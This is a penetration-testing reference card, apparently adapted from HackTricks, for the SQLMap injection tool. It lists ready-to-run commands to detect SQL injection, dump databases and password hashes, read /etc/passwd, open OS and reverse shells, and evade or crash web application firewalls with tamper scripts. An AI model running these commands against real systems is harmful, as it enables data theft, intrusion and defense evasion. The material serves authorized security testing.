# SQLMap Operation & Tamper Reference

`pentesting-web/sql-injection/sqlmap.md` · **tool** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/sql-injection/sqlmap.md)

> Reference for driving SQLMap: request placement, detection technique selection, DB/data enumeration, OS shell/file access, WAF-evasion tamper scripts, and newer transport/evasion switches.

## Fire when you see (fingerprints)
- A confirmed or suspected SQL injection point in a GET/POST param, cookie, or header
- Captured request available (req.txt from Burp/ZAP)
- WAF present (Cloudflare / Lua-Nginx) requiring tamper-based evasion
- DBMS error messages or boolean/time differentials observed


## Detection
- Mark the injection position with '*' (URL, --data, --cookie, --headers) or let sqlmap auto-find via -p
- Tune --level=5 --risk=3 to widen tested vectors/payloads
- --technique selects methods: B=boolean-blind, E=error-based, U=UNION, S=stacked, T=time-blind, Q=inline/OOB (default order BEUSTQ)
- --string / --not-string to calibrate boolean-blind true/false responses
- --prefix / --suffix to fix the injection context when auto-detection fails; or add payloads to /usr/share/sqlmap/data/xml/payloads/*.xml
- --union-char with an odd value to help UNION detection


## Exploitation
- Enumerate: --current-user --is-dba --hostname --users --passwords --privileges
- Dump: --dbs, --tables -D <db>, --columns -D <db> -T <tbl>, -C <col> --dump, --all
- Injection from a saved request: sqlmap -r req.txt
- Header/method injection: --cookie 'c=*', --headers='x-forwarded-for:127.0.0.1*', --method=PUT
- --eval python one-liner to re-process each payload before send (e.g. re-sign a Flask session cookie)
- Second-order: --second-order '<url-where-payload-surfaces>' (-r first-order request)
- Crawl + auto-exploit: --crawl=1 --forms --batch


## Escalation
- OS command exec: --os-cmd whoami
- Interactive OS shell: --os-shell
- Reverse shell / meterpreter: --os-pwn
- File read: --file-read=/etc/passwd (file write via tamper examples)


## Bypasses
- --tamper=<name> chains WAF-evasion transforms (dir: /usr/share/sqlmap/tamper)
- space2comment / space2dash / space2hash / space2mysqlblank — space obfuscation
- charencode / chardoubleencode / charunicodeencode / base64encode / percentage / overlongutf8 — encoding
- randomcase / randomcomments / versionedkeywords / modsecurityversioned — keyword obfuscation for ModSecurity/MySQL
- between / greatest (replace >), equaltolike (replace =), symboliclogical (AND/OR -> &&/||)
- xforwardedfor / varnish — inject spoofed IP headers
- luanginxmore — POST-only, prepends ~4.2M dummy params to crash poorly configured Lua-Nginx WAFs (e.g. Cloudflare); use with --method=POST, expect huge requests
- --random-agent / --mobile UA spoof; --proxy-file + --proxy-freq N rotate proxies to dodge IP throttling


## Payloads
```
sqlmap -r req.txt --current-user
sqlmap -u 'http://t/?id=1' -p id --technique=BT --batch
sqlmap -u 'http://t' --data 'username=*&password=*'
sqlmap -u 'http://t' --headers='referer:*' --method=PUT
sqlmap http://t/sqli --eval "from flask_unsign import session as s; session=s.sign({'uid':session},secret='SECRET')" --cookie='session=*' --dump
python sqlmap.py -r r.txt --dbms MySQL --second-order 'http://app/wishlist' -v 3
sqlmap -u 'http://t/?id=1' -p id --os-shell
sqlmap -u 'http://t/' --crawl=1 --forms --batch --level=5 --risk=3
```


## Tools
- sqlmap (>=1.9.x)
- SQLMapping (taurusomar.github.io/sqlmapping) command generator
- flask_unsign (with --eval)
- SQLMap Command Builder (vizzdoom)


## Notes
- --http2 forces HTTP/2 (combine with --force-ssl) to slip past front-ends that rate-limit HTTP/1.1
- --offline reuses cached session with zero network traffic; --purge wipes session/output dir
- --batch accepts all default prompt answers (non-interactive)


## Related
- sqlmap/second-order-injection-sqlmap.md
- sql-injection
- WAF bypass
